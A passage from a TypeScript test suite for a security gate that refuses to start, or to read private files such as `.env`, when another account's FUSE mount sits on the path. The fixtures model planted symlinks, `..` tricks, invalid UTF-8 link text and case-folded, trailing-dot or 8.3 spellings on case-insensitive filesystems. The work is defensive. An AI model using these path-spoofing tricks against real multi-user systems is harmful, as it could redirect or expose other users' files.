    expect(control.lstatSyncCalls.filter((entry) => entry === made)).toEqual([]);
  });

  /* A CIFS share mounted with nocase over a server that keeps case, or an
   * ntfs3 disk mounted with nocase, can list both `THEIRMOUNT` and
   * `theirmount` and find the entry another account mounted on at
   * `theirmount` by either name. So in a folder that holds such a top as an
   * entry, a listed name that is the top's own name once both are
   * NFC-normalized and case-folded refuses the start too, and nothing looks
   * that name up. The fs fake lists both names. */
  it('refuses the start, and looks nothing up there, where the way to a folder it guards passes a listed name that folds to the own name of another account’s FUSE mount top', () => {
    folder(home, 0o700);
    const share = folder(path.join(root, 'share'), 0o777);
    const spelled = folder(path.join(share, 'THEIRMOUNT'), 0o700);
    const guarded = folder(path.join(spelled, '.anton'), 0o700);
    others = [guarded];
    const top = path.join(share, 'theirmount');
    control.mountInfo = fuseLine(top, theirs());
    control.listedNames.set(share, ['THEIRMOUNT', 'theirmount']);
    const looksAtSpelled = () => [...control.lstatSyncCalls, ...control.readlinks].filter((entry) => entry === spelled || entry.startsWith(`${spelled}${path.sep}`));

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toStrictEqual({ kind: 'others-fuse-beside', top, folder: guarded });
    expect(refusalOfFileAt(path.join(guarded, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(looksAtSpelled()).toEqual([]);
  });

  /* The gate's fold joins the dotless ı with i, which Python's str.casefold
   * keeps apart, and the capital sharp ẞ with ss, which it joins too
   * (`foldedName`): a disk that ignores case may find one entry by either,
   * as anton's and cowork-server's gates take it. The fs fake lists both
   * names. */
  it.each([
    ['a dotless ı', 'theırs', 'theirs'],
    ['a capital sharp ẞ', 'STRAẞE', 'strasse'],
  ])('refuses the start, and looks nothing up there, where the way passes a listed name with %s that folds to the own name of another account’s FUSE mount top', (_case, spelledName, topName) => {
    folder(home, 0o700);
    const share = folder(path.join(root, 'share'), 0o777);
    const spelled = folder(path.join(share, spelledName), 0o700);
    const guarded = folder(path.join(spelled, '.anton'), 0o700);
    others = [guarded];
    const top = path.join(share, topName);
    control.mountInfo = fuseLine(top, theirs());
    control.listedNames.set(share, [spelledName, topName]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toStrictEqual({ kind: 'others-fuse-beside', top, folder: guarded });
    expect([...control.lstatSyncCalls, ...control.readlinks].filter((entry) => entry === spelled || entry.startsWith(`${spelled}${path.sep}`))).toEqual([]);
  });

  /* Where the ways part in a folder whose listing shows both names byte for
   * byte, the two are two entries only where they don't fold to one name,
   * as `THEIRS` and `theirs` do on a CIFS share mounted with `nocase` that
   * lists both: there a lookup of either may find the same entry, so the
   * gate looks at both, finds the folder that holds another account's mount
   * on the way, and refuses with no lookup below it. The fs fake finds
   * `THEIRS` as `theirs` and lists both. */
  it('refuses the start, and looks nothing up below it, where the way passes a listed name that folds to the name of a folder above another account’s FUSE mount top', () => {
    folder(home, 0o700);
    const share = folder(path.join(root, 'share'), 0o777);
    const made = folder(path.join(share, 'theirs'), 0o755);
    const top = folder(path.join(made, 'x'), 0o700);
    folder(path.join(top, '.anton'), 0o700);
    const spelled = path.join(share, 'THEIRS');
    control.respelled.set(spelled, made);
    const guarded = path.join(spelled, 'x', '.anton');
    others = [guarded];
    control.mountInfo = fuseLine(top, theirs());
    control.listedNames.set(share, ['THEIRS', 'theirs']);
    control.syncLookupsFail = new Set([top, path.join(spelled, 'x')]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toStrictEqual({ kind: 'others-fuse-mount', top, folder: guarded });
    expect(control.syncLookups).toEqual([]);
  });

  /* The listing tells two names apart only where it shows both: on vfat a
   * lookup of `share.` finds `share`, and the folder lists only `share`, so
   * the gate looks at both, and refuses. The fs fake finds `share.` as
   * `share`. */
  it('refuses the start, and looks nothing up below it, where the way passes a name the folder doesn’t list that finds the folder above another account’s FUSE mount top', () => {
    folder(home, 0o700);
    const share = folder(path.join(root, 'share'), 0o777);
    const top = folder(path.join(share, 'x'), 0o700);
    folder(path.join(top, '.anton'), 0o700);
    const spelled = path.join(root, 'share.');
    control.respelled.set(spelled, share);
    const guarded = path.join(spelled, 'x', '.anton');
    others = [guarded];
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(spelled, 'x')]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toStrictEqual({ kind: 'others-fuse-mount', top, folder: guarded });
    expect(control.syncLookups).toEqual([]);
  });

  /* Where the folder doesn't list the top's own name, as a top the table
   * names by its 8.3 short name, `ANTON~1`, a folder made at the name on
   * the way would not let the start go on, so the refusal says only to
   * unmount it. */
  it('says nothing of a folder to make where the folder doesn’t list the own name of another account’s FUSE mount top', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    folder(path.join(shared, 'anton-data'), 0o700);
    const top = path.join(shared, 'ANTON~1');
    fs.symlinkSync(path.join(shared, 'anton'), anton);
    control.mountInfo = fuseLine(top, theirs());

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toStrictEqual({ kind: 'others-fuse-beside', top, folder: anton });
    expect(refused?.message).not.toContain('mkdir');
    const file = refusalOfFileAt(path.join(anton, '.env'), LINUX);
    expect(file).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(file?.missing).toBeUndefined();
  });

  /* The table's last line at a mount point is not always the mount on top:
   * root's `mount --move` of an older mount onto a point keeps that mount's
   * earlier place in the table. So every line counts, and another account's
   * FUSE mount at a folder on the way refuses the start though a later line,
   * as root's tmpfs, sits at the same point. */
  it('refuses the start for another account’s FUSE mount on the way to ~/.anton, though the table lists root’s mount at the same point after it', () => {
    folder(home, 0o700);
    const point = folder(path.join(root, 'mnt'), 0o755);
    fs.symlinkSync(path.join(point, 'anton'), anton);
    control.mountInfo = fuseLine(point, theirs()) + `37 36 0:51 / ${point} rw,nosuid - tmpfs tmpfs rw\n`;
    control.syncLookupsFail = new Set([point]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: point, folder: anton });
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: point });
    expect(control.syncLookups).toEqual([]);
  });

  /* A walk that ends early stood last in the folder that holds the name it
   * stopped at, and only a top below that name counts there, so a top that
   * folder holds off the walk's way lets the start go on. */
  it('passes where the walk to ~/.anton ends early in a shared folder that holds another account’s FUSE mount off its way', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'team', 'mnt'), 0o700);
    fs.symlinkSync(path.join(shared, 'anton'), anton);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  /* A check after the gate keeps a top it found at or below the folder by
   * the table's path, though a look the folder's names then need fails, or
   * the folder's own lstat fails. Each case makes that failure, given the
   * top of another account's mount far from the home. */
  it.each([
    ['the lstat of the home fails with EIO', () => control.lstatFails.set(home, 'EIO')],
    ['the look at a folder off the home’s way fails with EIO', (far: string) => {
      control.readdirFails.set(path.dirname(root), 'EACCES');
      control.lstatFails.set(path.join(path.dirname(root), path.relative(path.dirname(root), far).split(path.sep)[0]), 'EIO');
    }],
  ])('refuses the home’s tree and the sidecar’s start for another account’s FUSE mount at the home’s accounts, by its path, where %s', (_case, fail) => {
    folder(home, 0o700);
    const accounts = folder(path.join(home, 'accounts'), 0o700);
    const far = desktopMountElsewhere(4242);
    control.mountInfo = fuseLine(accounts, theirs()) + fuseLine(far, theirs()).replace(/^36 25/, '37 25');
    control.syncLookupsFail = new Set([accounts]);
    fail(far);

    expect(refusalOfFolderTree(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: accounts });
    expect(startRefusalOfHome(home, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: accounts });
    expect(control.syncLookups).toEqual([]);
  });

  /* The walk needs no lstat of the folders on the way to a top, so where the
   * lstat of the shared folder that holds it fails, while another such
   * mount sits far away, the listing rule still holds there, at the gate
   * and at each check after it. */
  it('refuses the start, and a file’s check, where ~/.anton links to a name a shared folder doesn’t list beside another account’s FUSE mount, though that folder’s lstat fails and another such mount sits far away', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'theirs'), 0o700);
    fs.symlinkSync(path.join(shared, 'theirs.'), anton);
    control.lstatFails.set(shared, 'EIO');
    control.mountInfo = fuseLine(top, theirs()) + fuseLine(desktopMountElsewhere(4242), theirs()).replace(/^36 25/, '37 25');
    control.syncLookupsFail = new Set([top, path.join(shared, 'theirs.')]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton, missing: path.join(shared, 'theirs.') });
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* The same holds for a home's own name: another account that can write the
   * folder that holds the home mounts on `.COWORK-TEST`, and the home's path
   * spells it `.cowork-test`, which the folder doesn't list, as before boot
   * makes the home, or which the folder can't list. */
  it.each([
    ['lists only the top', null],
    ['can’t be listed', 'EACCES'],
  ])('refuses the start, and reads, writes and pins nothing, where a Cowork home’s own name differs from the top of another account’s FUSE mount only in case, and the folder that holds both %s', async (_case, listingFails) => {
    folder(anton, 0o700);
    const top = folder(path.join(root, '.COWORK-TEST'), 0o700);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, home]);
    if (listingFails !== null) control.readdirFails.set(root, listingFails);
    const env = path.join(home, '.env');

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: home });
    expect(refusalOfHome(home, LINUX)?.entry).toBe(top);
    expect(startRefusalOfHome(home, LINUX)?.entry).toBe(top);
    expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${top}`);
    expect(refusalOfFileAt(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  /* The readers, and the sweep for each folder it lists, judge a name itself
   * by the same rule before its lstat (`refusalOfName`), so a top at the
   * very name, in another case than the user's path spells it, gets no lstat
   * either. */
  it('takes a file whose own name differs only in case from the top of another account’s FUSE mount as that top, before any lookup of it', () => {
    folder(home, 0o700);
    const theirFolder = folder(path.join(root, 'their-folder', 'a'), 0o755);
    const top = write(path.join(theirFolder, 'ACTIVE-ORG.JSON'), 0o644);
    fs.symlinkSync(path.dirname(theirFolder), path.join(home, 'accounts'));
    const file = path.join(home, 'accounts', 'a', 'active-org.json');
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(theirFolder, 'active-org.json')]);

    expect(refusalOfName(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(file, LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  /* The other way round: the table names the top by a spelling the folder
   * doesn't list, the spelling of the lookup that made the mount, while the
   * folder lists the entry by the name it was made with, and the user's
   * path names that entry by it. A top whose own name the listing doesn't
   * show may sit on any entry there, the user's own included, so the gate
   * refuses the start, naming that top. The fs fake fails, and records, each
   * lookup at the entry the user's path names, which such a filesystem
   * takes to the top. */
  it.each([
    ['in another case', 'THEIRS', 'theirs'],
    ['with a dot at its end', 'anton', 'anton.'],
    ['as an 8.3 short name', 'anton', 'ANTON~1'],
  ])('refuses the start, and reads no file, where the table spells the top of another account’s FUSE mount %s, which the shared folder doesn’t list, and ~/.anton links to the entry that folder lists', async (_case, made, tabled) => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = folder(path.join(shared, made), 0o700);
    write(path.join(target, '.env'), 0o600, 'A=1\n');
    fs.symlinkSync(target, anton);
    const top = path.join(shared, tabled);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, target]);
    const env = path.join(anton, '.env');
    const opened: string[] = [];
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before') opened.push(entry);
    };

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton });
    expect(refusalOfFileAt(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfFolderTree(anton, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfName(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(await readOwnFile(env, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(opened).toEqual([]);
    expect(control.syncLookups).toEqual([]);
  });

  /* A folder lists each entry once, by the name it was made with, so a name
   * it doesn't list, one not made yet included, may be another spelling of
   * any entry there, as `anton.` of `anton` or `THEIR-~1` of `their-files`
   * on vfat. Where another account mounted its filesystem on an entry the
   * shared folder lists, and `~/.anton` links to a name that folder doesn't
   * list, the gate refuses the start, naming that top. Since the folder
   * lists that top's own name, and the name folds to no top's own name, a
   * folder made at that name is listed by it, so the refusal also gives it
   * as the folder to make, and once it is made the start goes on. */
  it('refuses the start, and reads no file, where ~/.anton links to a name not made yet beside another account’s FUSE mount on an entry the shared folder lists, and says to make it', async () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = path.join(shared, 'anton');
    fs.symlinkSync(target, anton);
    const top = folder(path.join(shared, 'their-files'), 0o700);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, target]);
    const env = path.join(anton, '.env');

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton, missing: target });
    expect(refused?.message?.endsWith(`then start Cowork again. If ${target} isn't there yet, make it (mkdir -m 700 ${target}) and start Cowork again instead`)).toBe(true);
    expect(refusalOfFileAt(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(await readOwnFile(env, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(control.syncLookups).toEqual([]);

    control.syncLookupsFail = new Set([top]);
    folder(target, 0o700);
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);
  });

  /* Two names the folder lists byte for byte are two entries. So another
   * account's mount on its own folder beside the user's, as `shared/theirs`
   * beside `shared/anton`, lets the start go on, and the readers read the
   * user's file. */
  it('passes ~/.anton beside another account’s FUSE mount on another entry the shared folder lists', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = path.join(shared, 'anton');
    write(path.join(target, '.env'), 0o600, 'A=1\n');
    fs.symlinkSync(target, anton);
    mountAt(folder(path.join(shared, 'theirs'), 0o700));

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toBeNull();
    expect(readOwnTextFileSync(path.join(anton, '.env'), LINUX)).toBe('A=1\n');
    expect(control.readdirs).toContain(shared);
    expect(control.syncLookups).toEqual([]);
  });

  /* A filesystem that keeps case lists both `theirs` and `THEIRS`, but one
   * mounted with `nocase`, as a CIFS share or an ntfs3 disk, can list both
   * and find the entry another account mounted on by either name, and the
   * gate can't tell the two apart without a lookup there. So a listed name
   * that folds to the own name of another account's mount top in that
   * folder refuses the start, naming that top, with no folder to make. */
  it.skipIf(FOLDS_CASE)('refuses the start, with no lookup there, where the user’s own folder sits beside another account’s FUSE mount whose top differs from it only in case', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const top = folder(path.join(root, 'THEIRS'), 0o700);
    const mine = folder(path.join(root, 'theirs'), 0o700);
    folder(path.join(mine, 'a'), 0o700);
    const accounts = path.join(home, 'accounts');
    fs.symlinkSync(mine, accounts);
    mountAt(top);
    control.syncLookupsFail = new Set([top, mine]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toStrictEqual({ kind: 'others-fuse-beside', top, folder: accounts });
    expect(control.syncLookups).toEqual([]);
  });

  /* A listing reads a folder's names as bytes, and the rule reads them as
   * the table's text is read (`mountTableText`), so a top whose own name
   * holds a byte in no valid UTF-8 sequence, which only Linux lets a name
   * hold, is one the listing shows, and the user's own entry the folder lists
   * beside it passes. */
  it.runIf(process.platform === 'linux')('passes the user’s own folder beside another account’s FUSE mount whose top’s name holds a byte in no valid UTF-8 sequence', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = path.join(shared, 'anton');
    write(path.join(target, '.env'), 0o600, 'A=1\n');
    fs.symlinkSync(target, anton);
    const top = Buffer.concat([Buffer.from(shared + path.sep), Buffer.from([0xff])]);
    fs.mkdirSync(top, { mode: 0o700 });
    control.mountInfo = Buffer.concat([Buffer.from('36 25 0:50 / '), top, Buffer.from(` rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${theirs()},group_id=0,allow_other\n`)]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(readOwnTextFileSync(path.join(anton, '.env'), LINUX)).toBe('A=1\n');
  });

  /* The gate compares the walk's path with the table's a name at a time,
   * and where two names differ in a folder whose listing doesn't show both
   * apart, it looks at both entries and compares their device and inode
   * (`sameEntry`), so a path that spells a folder above the top another
   * way, as `share` for `SHARE` on a filesystem that ignores case, still
   * stands in that folder, and meets the top at its own name there. The fs
   * fake finds `share` as `SHARE`. */
  it.each([
    ['at it', (share: string) => path.join(share, 'x')],
    ['inside it', (share: string) => path.join(share, 'x', 'anton')],
  ])('refuses the start, and reads no file, where ~/.anton spells a folder above the top of another account’s FUSE mount in another case and links %s', async (_case, linkTo) => {
    folder(home, 0o700);
    const made = folder(path.join(root, 'b', 'SHARE'), 0o777);
    const top = folder(path.join(made, 'x'), 0o700);
    const share = path.join(root, 'b', 'share');
    control.respelled.set(share, made);
    fs.symlinkSync(linkTo(share), anton);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(share, 'x')]);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: anton });
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(path.join(anton, '.env'), LINUX)).toBeNull();
    expect(await readOwnFile(path.join(anton, '.env'), LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(control.syncLookups).toEqual([]);
  });

  /* A walk that ends at a guarded folder by another spelling of its path, as
   * `share` for `SHARE` on a filesystem that ignores case, meets no top on
   * the way and none by the table's paths. The gate's look at both
   * spellings, where the listing doesn't show both apart, finds one entry,
   * so that folder holds such a top at some depth, the mount is inside the
   * guarded folder, and the start is refused. The second line's look below
   * a folder takes it the same way. */
  it.each([
    ['at an entry of', ['x']],
    ['further down in', ['x', 'y']],
  ])('refuses the start where ~/.anton links to a folder by another spelling of its path, and another account’s FUSE mount sits %s that folder', (_case, below) => {
    folder(home, 0o700);
    const made = folder(path.join(root, 'b', 'SHARE'), 0o777);
    const top = folder(path.join(made, ...below), 0o700);
    const share = path.join(root, 'b', 'share');
    control.respelled.set(share, made);
    fs.symlinkSync(share, anton);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(share, ...below)]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top, folder: anton });
    expect(refusalOfFolderTree(anton, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* Where the folder that holds such a top can't be listed, as a folder the
   * user may search but not list, or one removed while the gate looks, the
   * gate can't tell which entry a lookup there finds, while the kernel's
   * lookup by name there needs only the search bit. So the gate refuses the
   * start, naming that top, and the second line takes the name as reaching
   * it. */
  it.each([
    ['at another name', 'EACCES', 'theirs'],
    ['at a case variant', 'EACCES', 'Anton'],
    ['at another name', 'ENOENT', 'theirs'],
  ])('refuses the start, and reads no file, where a shared folder on the way to ~/.anton holds another account’s FUSE mount top %s, and its listing fails with %s', async (_case, code, other) => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = path.join(shared, 'anton');
    write(path.join(target, '.env'), 0o600, 'A=1\n');
    fs.symlinkSync(target, anton);
    const top = path.join(shared, other);
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, target]);
    control.readdirFails.set(shared, code);
    const opened: string[] = [];
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before') opened.push(entry);
    };
    const env = path.join(anton, '.env');

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton });
    expect(refusalOfFileAt(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfFolderTree(anton, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfName(env, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(env, LINUX)).toBeNull();
    expect(await readOwnFile(env, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(opened).toEqual([]);
    expect(control.syncLookups).toEqual([]);
  });

  /* The walk compares its path with a top's one name at a time, and where
   * the names differ in a folder it can't list, as a `/home` the user may
   * search but not list at 0711, it looks at the entry the table's path
   * names there by an lstat, once per start, and compares it with its own
   * by device and inode. So the start goes on where another account's FUSE
   * mount sits in that account's own home, below `/home`, and where it sits
   * below a folder in that home the user may not search, and the gate looks
   * at nothing below that home. */
  it.each([
    ['in that account’s home', (them: string) => folder(path.join(them, 'mnt'), 0o700), (): string | null => null],
    ['below a folder in that home the user may not search', (them: string) => path.join(them, 'private', 'mnt'), (them: string) => path.join(them, 'private')],
  ])('passes a home in a /home it can’t list, with another account’s FUSE mount %s', (_case, makeTop, unsearchable) => {
    const homeFolder = folder(path.join(root, 'home'), 0o711);
    const mine = folder(path.join(homeFolder, 'me'), 0o700);
    const them = folder(path.join(homeFolder, 'them'), 0o700);
    homes = [folder(path.join(mine, '.cowork'), 0o700)];
    others = [folder(path.join(mine, '.anton'), 0o700)];
    const top = makeTop(them);
    const locked = unsearchable(them);
    if (locked !== null) control.lstatFails.set(locked, 'EACCES');
    control.readdirFails.set(homeFolder, 'EACCES');
    mountAt(top);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.lstatSyncCalls.filter((entry) => entry === them)).toHaveLength(1);
    expect(control.lstatSyncCalls.filter((entry) => entry.startsWith(`${them}${path.sep}`))).toEqual([]);
    expect(control.syncLookups).toEqual([]);
  });

  /* The gate keeps its look at the user's own entry where the ways part for
   * the whole start too, as it keeps its look at the entry the table's path
   * names there, however many folders it guards below that entry and
   * however many of another account's FUSE mounts it compares it with. */
  it('looks at the user’s own home in a /home it can’t list once per start, however many folders it guards there and mounts it compares it with', () => {
    const homeFolder = folder(path.join(root, 'home'), 0o711);
    const mine = folder(path.join(homeFolder, 'me'), 0o700);
    const them = folder(path.join(homeFolder, 'them'), 0o700);
    homes = [folder(path.join(mine, '.cowork'), 0o700)];
    others = [folder(path.join(mine, '.anton'), 0o700)];
    const tops = [folder(path.join(them, 'one'), 0o700), folder(path.join(them, 'two'), 0o700)];
    control.readdirFails.set(homeFolder, 'EACCES');
    control.mountInfo = fuseLine(tops[0], theirs()) + fuseLine(tops[1], theirs()).replace(/^36 25/, '37 25');

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.lstatSyncCalls.filter((entry) => entry === mine)).toHaveLength(1);
    expect(control.lstatSyncCalls.filter((entry) => entry === them)).toHaveLength(1);
  });

  /* Of two tops, one inside the other, the outer one is the one to unmount:
   * the inner one sits on that account's own filesystem, and the folder
   * that holds it is the outer top itself, which the gate never looks up. */
  it('names the outer of two of another account’s FUSE mount tops, one inside the other, with no lookup at the outer one, where ~/.anton links to another spelling of it', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const outer = folder(path.join(shared, 'theirs'), 0o700);
    const inner = folder(path.join(outer, 'inner'), 0o700);
    control.mountInfo = fuseLine(outer, theirs()) + fuseLine(inner, theirs()).replace(/^36 25/, '37 36');
    control.syncLookupsFail = new Set([outer, path.join(shared, 'theirs.')]);

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(control.syncLookups).toEqual([]);

    fs.rmSync(anton, { recursive: true });
    fs.symlinkSync(path.join(shared, 'theirs.'), anton);
    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top: outer, folder: anton, missing: path.join(shared, 'theirs.') });
    expect(refused?.message).toContain(`sudo umount ${outer})`);
    expect(refusalOfFileAt(path.join(anton, '.env'), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: outer });
    expect(control.syncLookups).toEqual([]);
  });

  /* The kernel's lookup of a path ends at a name that isn't there (ENOENT),
   * one below a file (ENOTDIR) or one in a folder the user may not search
   * (EACCES, which root never meets), and the gate's walk ends there too. Where a `..` follows that
   * name, at once or a name later, where it climbs to depends on where that
   * name leads, which another account can make a link that leads anywhere
   * once it is there, and a look at the rest of the path by its names alone
   * would drop the name and the `..` and miss the link after them, as
   * `shared/evil` onto that account's mount. So the gate refuses the start
   * as one it can't follow. */
  it.each(([
    ['ENOENT', 'right after it', (shared: string) => `${shared}/nope/../evil`],
    ['ENOENT', 'a name later', (shared: string) => `${shared}/nope/a/../../evil`],
    ['ENOTDIR', 'right after it', (shared: string) => {
      write(path.join(shared, 'file'), 0o644);
      return `${shared}/file/x/../../evil`;
    }],
    ['EACCES', 'right after it', (shared: string) => {
      folder(path.join(path.dirname(shared), 'locked', 'x'), 0o700);
      fs.chmodSync(path.join(path.dirname(shared), 'locked'), 0o000);
      return `${path.dirname(shared)}/locked/x/../../shared/evil`;
    }],
  ] as [string, string, (shared: string) => string][]).filter(([code]) => code !== 'EACCES' || process.getuid!() !== 0))('refuses the start where %s ends the walk to a folder it guards, and a .. comes %s', (code, _when, linkText) => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const mounted = folder(path.join(root, 'theirs'), 0o700);
    fs.symlinkSync(mounted, path.join(shared, 'evil'));
    try {
      fs.symlinkSync(linkText(shared), anton);
      mountAt(mounted);

      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: anton });
      expect((refused?.cause as NodeJS.ErrnoException).code).toBe(code);
      expect(control.syncLookups).toEqual([]);
    } finally {
      if (fs.existsSync(path.join(root, 'locked'))) fs.chmodSync(path.join(root, 'locked'), 0o700);
    }
  });

  /* Node reads a link's text as UTF-8, so the text of a link that holds a
   * byte no valid UTF-8 holds would read with that byte replaced, naming a
   * path that isn't there, while the kernel follows the link's own bytes.
   * Another account plants such a link at the home's `accounts`, while an
   * older build leaves the home open. The gate can't tell where it leads, so
   * it refuses the start, and a reader takes a file through it as none,
   * without a look at the file. */
  it('refuses the start, and reads no file, through a link whose text is no valid UTF-8', async () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const accounts = path.join(home, 'accounts');
    fs.symlinkSync(Buffer.concat([Buffer.from(path.join(root, 'b') + path.sep), Buffer.from([0xff])]), accounts);
    control.mountInfo = fuseLine(desktopMountElsewhere(4242), theirs());
    const file = path.join(accounts, 'a', 'active-org.json');
    const opened: string[] = [];
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before') opened.push(entry);
    };

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: accounts });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('EILSEQ');
    expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'another-owner', entry: accounts });
    expect(readOwnTextFileSync(file, LINUX)).toBeNull();
    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(opened).toEqual([]);
    expect(warnings('private_files_skipped_a_file_another_account_owns_in_a_home')).toHaveLength(1);
    // The sweep's and boot's data record's checks of a root and of a name in it, and the sweep itself.
    expect(refusalOfFolderTree(path.join(accounts, 'a'), LINUX)).toMatchObject({ refusal: 'another-owner', entry: accounts });
    expect(refusalOfName(path.join(accounts, 'a', 'orgs'), LINUX)).toMatchObject({ refusal: 'another-owner', entry: accounts });
    const platform = Object.getOwnPropertyDescriptor(process, 'platform')!;
    Object.defineProperty(process, 'platform', { value: 'linux' });
    try {
      sweepStaleQuarantineRoots(home);
    } finally {
      Object.defineProperty(process, 'platform', platform);
    }
    expect(control.readdirs.filter((listed) => listed.startsWith(accounts))).toEqual([]);
  });

  /* An administrator's FUSE mount is no other account's top, as in anton's
   * and cowork-server's gates: the gate drops it before it walks. So beside
   * only such a mount elsewhere, it looks nothing up, and a link whose text
   * is no valid UTF-8 refuses the start only beside another account's. */
